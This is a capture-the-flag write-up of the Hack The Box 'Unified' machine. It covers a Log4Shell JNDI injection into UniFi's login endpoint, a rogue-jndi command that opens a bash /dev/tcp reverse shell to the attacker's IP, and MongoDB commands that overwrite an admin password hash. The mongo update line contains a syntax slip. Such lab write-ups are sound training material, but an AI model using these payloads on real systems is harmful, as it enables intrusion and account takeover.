---
title: Unified
tags:
  - HTB
  - Linux
  - Web
  - Very Easy
  - Log4Shell
---

# Unified

**Difficulty:** Very Easy · **OS:** Linux · **Technique:** Log4Shell (CVE-2021-44228)

## Recon

`nmap` shows four open ports: 22 (SSH), 6789, 8080, and 8443. The interesting one is 8443, which serves the **UniFi Network Application 6.4.54** over HTTPS behind a self-signed certificate.

## Foothold - Log4Shell

UniFi 6.4.54 bundles Log4j 2.13, which is vulnerable to Log4Shell (CVE-2021-44228). The `/api/login` endpoint writes the `remember` value to the log without sanitizing it, so a JNDI lookup placed there gets evaluated by Log4j.

### Hiccup: no callback with tcpdump

I fuzzed all four fields of the login request with `${jndi:ldap://10.10.14.229:1389/a}` (sent as a JSON body through Burp Repeater). My first mistake was the listener: I ran `tcpdump`, and later listened on UDP 53 (DNS). Neither is enough - a packet sniffer can *see* a connection but can't *answer* the LDAP request, so the target never receives a payload. Log4Shell needs a server that responds with a malicious object.

### Hiccup: missing `$`

My initial payload was `{jndi:ldap://…}` - no leading `$`. That's just a literal string in the log, not a lookup, so nothing fires. The correct form is `${jndi:ldap://…}`.

### Hiccup: 389 vs 1389

I tried both ports; 389 is the standard LDAP port but `rogue-jndi` defaults to 1389. The port only matters insofar as it matches whatever your LDAP server is actually listening on.

### Finding the vulnerable field via timing

Rather than guess, I watched response times while injecting each field. The `username` field's response came back noticeably later than the others - a sign the lookup was being evaluated there. (`remember` is the classic sink on this box; both end up in the log.)

### Working exploit

With the syntax fixed and a real `rogue-jndi` server serving a Tomcat gadget chain, the callback finally arrived:

```bash
java -jar RogueJndi-1.1.jar \
  --command "bash -c 'bash -i >& /dev/tcp/10.10.14.229/4444 0>&1'" \
  --hostname 10.10.14.229
```

```json
{"username":"admin","password":"admin","remember":"${jndi:ldap://10.10.14.229:1389/o=tomcat}"}
```

This returned a reverse shell as `unifi`. The user flag was in `/home/michael/user.txt`.

## Privilege escalation - MongoDB

### Finding the database

`ps aux` showed `mongod` running on `127.0.0.1:27117`, with its data directory at `/usr/lib/unifi/data/db`. UniFi stores its configuration in a MongoDB database named `ace`, and there's no authentication on this instance:

```bash
mongo --port 27117 ace
```

### Change admin password

The `admin` collection has the credential of the UniFi `administrator` account. The hash is in the `x_shadow` field - a SHA-512 crypt (`$6$`) hash. Cracking the hash was unsuccessful so I tried to replace the hash instead.

```bash
mkpasswd -m sha-512 'Dumped123'
```

```
mongo --port 27117 ace --eval 'db.admin.update({"name":"administrator"
)},{$set:{"x_shadow":"$6$EpicqqyaVBZGyAsY$XtYiy.unC0/k0cqz7JdwlUIXExwVEXiEU76KXCC4SOr07h8X6R5B0BBm2tp8zFFe3909btGQfXnK3e9gU1U04/"}})'
```
### Reading the root password from the panel

I logged into the UniFi panel at `https://<target>:8443` with the `administrator`. Navigate to `Settings` > `Site`, **SSH Authentication** section exposed the root password in plain text: `NotACrackablePassword4U2022`. I SSH into the target with root credential and grabbed the root flag.

## Takeaways

- A self-signed cert and a login page are worth a vendor-CVE check - UniFi 6.4.54 is a famous Log4Shell target.
- For Log4Shell, the listener has to *answer* the lookup, not just sniff it.
- Timing is a free oracle: a delayed response tells you which field actually reached the logger.
- Application databases are full of secrets. This PE route is possible because the mongodb instance is unprotected.
